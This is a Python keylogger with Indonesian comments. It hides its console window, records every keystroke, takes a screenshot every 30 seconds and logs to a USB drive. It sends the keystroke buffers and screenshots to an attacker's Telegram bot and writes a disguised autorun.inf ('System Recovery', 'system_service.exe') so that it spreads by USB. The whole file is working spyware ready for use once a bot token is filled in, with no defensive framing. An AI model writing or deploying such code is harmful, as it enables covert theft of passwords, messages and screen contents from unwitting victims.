import os
import time
import threading
from datetime import datetime
import requests

try:
    import keyboard
    KEYBOARD_AVAILABLE = True
except ImportError:
    KEYBOARD_AVAILABLE = False
    print("[-] Keyboard module not available")

try:
    import pyautogui
    PYAUTOGUI_AVAILABLE = True
except ImportError:
    PYAUTOGUI_AVAILABLE = False
    print("[-] PyAutoGUI module not available")

try:
    from PIL import Image
    PIL_AVAILABLE = True
except ImportError:
    PIL_AVAILABLE = False
    print("[-] PIL module not available")

try:
    import win32gui
    import win32con
    win32gui.ShowWindow(win32gui.GetForegroundWindow(), win32con.SW_HIDE)
except:
    pass

# ========== KONFIGURASI TELEGRAM ==========
TELEGRAM_TOKEN = "YOUR_BOT_TOKEN_HERE"   # Ganti dengan token bot Anda
TELEGRAM_CHAT_ID = "YOUR_CHAT_ID_HERE"   # Ganti dengan chat ID Anda
# ==========================================

def send_telegram(text):
    """Kirim pesan ke Telegram"""
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": text}, timeout=5)
    except:
        pass

def send_photo_telegram(filepath):
    """Kirim screenshot ke Telegram"""
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto"
        with open(filepath, 'rb') as f:
            requests.post(url, files={'photo': f}, data={'chat_id': TELEGRAM_CHAT_ID}, timeout=10)
    except:
        pass

class Keylogger:
    def __init__(self):
        self.usb = self.cari_usb()
        if not self.usb:
            print("[-] USB tidak ditemukan")
            return
        
        self.log_file = os.path.join(self.usb, "log.txt")
        self.folder_screenshot = os.path.join(self.usb, "screenshots")
        os.makedirs(self.folder_screenshot, exist_ok=True)
        
        self.running = True
        self.total_screenshot = 0
        self.buffer = []
        self.buffer_size = 10
        self.last_send = time.time()
        
        send_telegram("✅ SYSTEM STARTED\n📂 USB: " + self.usb)
        print("[+] Log: " + self.log_file)

    def cari_usb(self):
        if os.name == 'nt':
            for d in range(ord('A'), ord('Z') + 1):
                drive = chr(d) + ':\\'
                if os.path.exists(drive):
                    try:
                        import ctypes
                        if ctypes.windll.kernel32.GetDriveTypeW(drive) == 2:
                            return drive
                    except:
                        pass
        return None

    def tulis_log(self, key):
        try:
            waktu = datetime.now().strftime("%H:%M:%S")
            
            if key == 'space':
                key = ' '
            elif key == 'enter':
                key = '\n'
            elif key == 'backspace':
                key = '[BS]'
            elif key == 'tab':
                key = '[TAB]'
            elif len(key) > 1:
                key = f'[{key.upper()}]'
            
            entry = f"[{waktu}] {key}"
            
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(entry + "\n")
            
            # Simpan ke buffer untuk Telegram
            self.buffer.append(key)
            
            # Kirim jika buffer penuh atau sudah 30 detik
            if len(self.buffer) >= self.buffer_size or (time.time() - self.last_send) >= 30:
                self.kirim_buffer()
                
        except:
            pass

    def kirim_buffer(self):
        if not self.buffer:
            return
        
        pesan = "📝 KEYLOG REPORT\n" + "="*20 + "\n"
        pesan += "".join(self.buffer)
        pesan += "\n" + "="*20
        send_telegram(pesan)
        
        self.buffer = []
        self.last_send = time.time()

    def ambil_screenshot(self):
        if not PYAUTOGUI_AVAILABLE or not PIL_AVAILABLE:
            return
        
        try:
            waktu = datetime.now().strftime("%Y%m%d_%H%M%S")
            nama = f"ss_{waktu}.png"
            path = os.path.join(self.folder_screenshot, nama)
            
            pyautogui.screenshot().save(path, 'PNG', optimize=True)
            self.total_screenshot += 1
            
            # Kirim ke Telegram
            send_photo_telegram(path)
            send_telegram(f"📸 SCREENSHOT #{self.total_screenshot}\n🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
            
            print(f"[+] Screenshot: {nama}")
        except:
            pass

    def thread_keyboard(self):
        while self.running:
            try:
                e = keyboard.read_event(suppress=True)
                if e.event_type == keyboard.KEY_DOWN:
                    self.tulis_log(e.name)
            except:
                time.sleep(1)

    def thread_screenshot(self):
        while self.running:
            try:
                self.ambil_screenshot()
                for _ in range(30):
                    if not self.running:
                        break
                    time.sleep(1)
            except:
                time.sleep(30)

    def mulai(self):
        if not self.usb:
            return False
        
        threads = []
        
        if KEYBOARD_AVAILABLE:
            t1 = threading.Thread(target=self.thread_keyboard, daemon=True)
            t1.start()
            threads.append(t1)
        
        if PYAUTOGUI_AVAILABLE:
            t2 = threading.Thread(target=self.thread_screenshot, daemon=True)
            t2.start()
            threads.append(t2)
        
        print("[+] Running... Press Ctrl+C to stop")
        
        try:
            while self.running:
                time.sleep(1)
                if not os.path.exists(self.usb):
                    send_telegram("⚠️ USB DISCONNECTED")
                    break
        except KeyboardInterrupt:
            print("\n[+] Stopping...")
        finally:
            self.running = False
            self.kirim_buffer()
            send_telegram(f"🛑 SYSTEM STOPPED\n📸 Total screenshots: {self.total_screenshot}")
            for t in threads:
                t.join(timeout=1)

def buat_autorun(usb):
    try:
        with open(os.path.join(usb, "autorun.inf"), 'w') as f:
            f.write("""[AutoRun]
open=system_service.exe
shellexecute=system_service.exe
icon=system_service.exe
label=System Recovery
""")
    except:
        pass

if __name__ == "__main__":
    if not KEYBOARD_AVAILABLE and not PYAUTOGUI_AVAILABLE:
        print("[-] Tidak ada kemampuan monitoring")
        exit(1)
    
    if TELEGRAM_TOKEN == "YOUR_BOT_TOKEN_HERE" or TELEGRAM_CHAT_ID == "YOUR_CHAT_ID_HERE":
        print("[!] WARNING: Ganti TOKEN dan CHAT_ID di script!")
        exit(1)
    
    app = Keylogger()
    if app.usb:
        buat_autorun(app.usb)
        app.mulai()
    else:
        print("[-] Colokkan USB dan jalankan ulang")
